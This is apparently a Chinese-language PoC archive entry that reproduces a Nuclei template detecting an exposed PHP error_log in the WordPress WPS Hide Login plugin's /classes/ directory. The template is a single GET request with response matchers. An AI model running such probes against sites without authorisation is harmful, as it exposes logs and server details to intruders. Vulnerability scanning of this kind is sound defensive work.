---
title: 'wp-wps-hide-login-log: WordPress WPS Hide Login - Error Log Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wpserveur
product: WordPress WPS Hide Login
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/wp-wps-hide-login-log.yaml
biupoc_url: https://poc.biu.life/ti/2IB9SeJrf93uvHn4SayR4i8704jMXYrKdxDcUB9rt95m-M0ff5VTu1HBAzbduc3yazPOeFmHiSui4nBS-2L1akLPteNYMz6E0fJHBKJV32ImPXgGNdY
references:
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-wps-hide-login-error-log-disclosure_28402
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/wp-wps-hide-login-log.yaml
- https://s4e.io/tools/wordpress-wps-hide-login-error-log-disclosure-detection-scanner
- https://wpscan.com/plugin/wps-hide-login/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wps-hide-login/wps-hide-login-19152-login-page-disclosure
- https://wordpress.org/plugins/wps-hide-login/
- https://blog.nintechnet.com/wordpress-wps-hide-login-fixed-security-issue/
- https://github.com/advisories/GHSA-qhhh-gxxv-pg3h
- https://github.com/advisories/GHSA-cwvf-77f4-2gc5
---

# wp-wps-hide-login-log: WordPress WPS Hide Login - Error Log Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2IB9SeJrf93uvHn4SayR4i8704jMXYrKdxDcUB9rt95m-M0ff5VTu1HBAzbduc3yazPOeFmHiSui4nBS-2L1akLPteNYMz6E0fJHBKJV32ImPXgGNdY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress WPS Hide Login
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

Detected whether the WPS Hide Login plugin’s /classes/ directory was exposed with directory listing enabled due to server misconfiguration, potentially disclosing PHP error logs or source code.

## PoC

```yaml
id: wp-wps-hide-login-log

info:
  name: WordPress WPS Hide Login - Error Log Disclosure
  author: pussycat0x
  severity: low
  description: |
    Detected whether the WPS Hide Login plugin’s /classes/ directory was exposed with directory listing enabled due to server misconfiguration, potentially disclosing PHP error logs or source code.
  reference:
    - https://wordpress.org/plugins/wps-hide-login/
  metadata:
    verified: false
    max-request: 1
  tags: wordpress,wp,wp-plugin,wps-hide-login,log,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/wps-hide-login/classes/error_log"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 || status_code == 500'
          - 'contains_any(body, "PHP Fatal error:", "PHP Warning:", "PHP Parse error:")'
          - 'contains(body, "wp-content/plugins/wps-hide-login")'
        condition: and
# digest: 4b0a00483046022100eba7b3159eb9a6665ccc32523e2d1a050f2c3c008968eacc65833d5a66c786ec022100a4505d572785e4bbee1351ed8d60e6ff2fc0ed9dfa2541c78292f4a2bbd41720:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-wps-hide-login-log-wordpress-wps-hide-login-error-log-disclosure.yaml`](../../pocs/2026/2026_wp-wps-hide-login-log-wordpress-wps-hide-login-error-log-disclosure.yaml)


## 参考链接

- https://pentest-tools.com/vulnerabilities-exploits/wordpress-wps-hide-login-error-log-disclosure_28402
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/wp-wps-hide-login-log.yaml
- https://s4e.io/tools/wordpress-wps-hide-login-error-log-disclosure-detection-scanner
- https://wpscan.com/plugin/wps-hide-login/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wps-hide-login/wps-hide-login-19152-login-page-disclosure
- https://wordpress.org/plugins/wps-hide-login/
- https://blog.nintechnet.com/wordpress-wps-hide-login-fixed-security-issue/
- https://github.com/advisories/GHSA-qhhh-gxxv-pg3h
- https://github.com/advisories/GHSA-cwvf-77f4-2gc5
